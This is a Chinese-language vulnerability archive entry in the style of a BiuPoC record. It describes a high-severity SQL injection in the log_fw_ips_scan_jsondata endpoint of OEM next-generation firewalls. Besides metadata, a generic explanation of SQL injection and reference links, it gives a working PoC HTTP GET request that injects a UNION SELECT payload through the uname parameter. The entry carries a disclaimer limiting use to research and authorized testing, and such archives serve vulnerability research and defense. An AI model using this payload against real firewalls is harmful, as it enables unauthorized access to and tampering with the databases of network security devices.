---
title: 多个厂商OEM下一代防火墙 log_fw_ips_scan_jsondata SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 下一代防火墙
published: '2024-11-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/1f7e9023-ad2f-4e1c-8787-00d2e27827fa
biupoc_url: https://poc.biu.life/ti/TUm7iDfugZh4r1d6Uq5gGeq2Rr7PekXRWxT6DUishc2AunGQU4S12q4jwuc9XZ7fiGAkf9Qb0NIOpcJ2f9Y-To7NeKyK6ELWwYXCGolrLNFF7pERBEiB-uSQo4pZJuzMcqFH97o
references:
- https://www.secevery.com/toBugInfo?id=1859196223133368321
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BB%BB%E5%AD%90%E8%A1%8C/%E4%BB%BB%E5%AD%90%E8%A1%8C%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Flog_fw_ips_scan_jsondata%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3458382.html
- https://www.yingjikeji.cn/sys-nd/693.html
- https://blog.csdn.net/idhalashao/category_12836759.html
- https://cn-sec.com/archives/3452849.html
- https://axsec.blog.csdn.net/article/details/143897475
---

# 多个厂商OEM下一代防火墙 log_fw_ips_scan_jsondata SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TUm7iDfugZh4r1d6Uq5gGeq2Rr7PekXRWxT6DUishc2AunGQU4S12q4jwuc9XZ7fiGAkf9Qb0NIOpcJ2f9Y-To7NeKyK6ELWwYXCGolrLNFF7pERBEiB-uSQo4pZJuzMcqFH97o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：下一代防火墙
- **收录日期**：2024-11-20
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /webui/?g=log_fw_ips_scan_jsondata&uname='+union+select+sqlite_version(),2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19--+ HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_多个厂商oem下一代防火墙-log-fw-ips-scan-jsondata-sql注入漏洞.http`](../../pocs/2024/2024_多个厂商oem下一代防火墙-log-fw-ips-scan-jsondata-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/1f7e9023-ad2f-4e1c-8787-00d2e27827fa
- https://www.secevery.com/toBugInfo?id=1859196223133368321
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BB%BB%E5%AD%90%E8%A1%8C/%E4%BB%BB%E5%AD%90%E8%A1%8C%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9Flog_fw_ips_scan_jsondata%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3458382.html
- https://www.yingjikeji.cn/sys-nd/693.html
- https://blog.csdn.net/idhalashao/category_12836759.html
- https://cn-sec.com/archives/3452849.html
- https://axsec.blog.csdn.net/article/details/143897475
